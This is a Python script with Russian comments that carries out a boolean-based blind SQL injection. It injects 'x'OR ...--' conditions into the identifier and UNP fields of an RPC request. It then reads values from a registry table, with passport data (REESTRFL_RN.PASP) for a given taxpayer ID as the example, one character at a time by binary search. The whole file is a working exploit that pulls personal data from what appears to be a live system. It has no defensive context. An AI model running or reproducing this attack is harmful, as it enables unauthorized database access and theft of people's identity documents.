"""Чтение значения колонки посимвольно через булев канал.

Значение берётся скалярным подзапросом из таблицы реестра по УНП,
символ за символом, двоичным поиском по алфавиту.

    python3 read_value.py <колонка> [унп] [таблица]
    python3 read_value.py REESTRFL_RN.PASP 100682474 REESTRFL_RN
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame_v, request, decode  # noqa: E402

FIO = 'Тест Тест Тест'
ALPHABET = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz -'


def truth(cond, channel='unp'):
    if channel == 'ident':
        frame = build_frame_v(ident="x'OR " + cond + "--", fio=FIO, mode=12, doctype=12)
    else:
        frame = build_frame_v(ident='', fio=FIO, unp="x'OR " + cond + "--", mode=10, doctype=12)
    st, data, _ = request(frame)
    return '//OK[' in decode(data)


def read_char(expr):
    """Возвращает символ в позиции, заданной выражением, или None."""
    lo, hi = 0, len(ALPHABET) - 1
    while lo < hi:
        mid = (lo + hi) // 2
        if truth("%s BETWEEN '%s' AND '%s'" % (expr, ALPHABET[0], ALPHABET[mid])):
            hi = mid
        else:
            lo = mid + 1
    char = ALPHABET[lo]
    return char if truth("%s='%s'" % (expr, char)) else None


def read_value(column, unp='100682474', table='REESTRFL_RN', channel='unp', limit=40):
    out = []
    for pos in range(1, limit + 1):
        expr = ("(SELECT SUBSTR(%s,%d,1) FROM %s WHERE UNP='%s')"
                % (column, pos, table, unp))
        if truth('%s IS NULL' % expr):
            break
        char = read_char(expr)
        if char is None:
            break
        out.append(char)
        print('  позиция %-3d %r' % (pos, char), flush=True)
    return ''.join(out)


def main():
    if len(sys.argv) < 2:
        raise SystemExit(__doc__)
    column = sys.argv[1]
    unp = sys.argv[2] if len(sys.argv) > 2 else '100682474'
    table = sys.argv[3] if len(sys.argv) > 3 else 'REESTRFL_RN'
    channel = sys.argv[4] if len(sys.argv) > 4 else 'unp'
    started = time.time()
    value = read_value(column, unp, table, channel)
    print('\n%s = %r  (%.1fs)' % (column, value, time.time() - started))


if __name__ == '__main__':
    main()
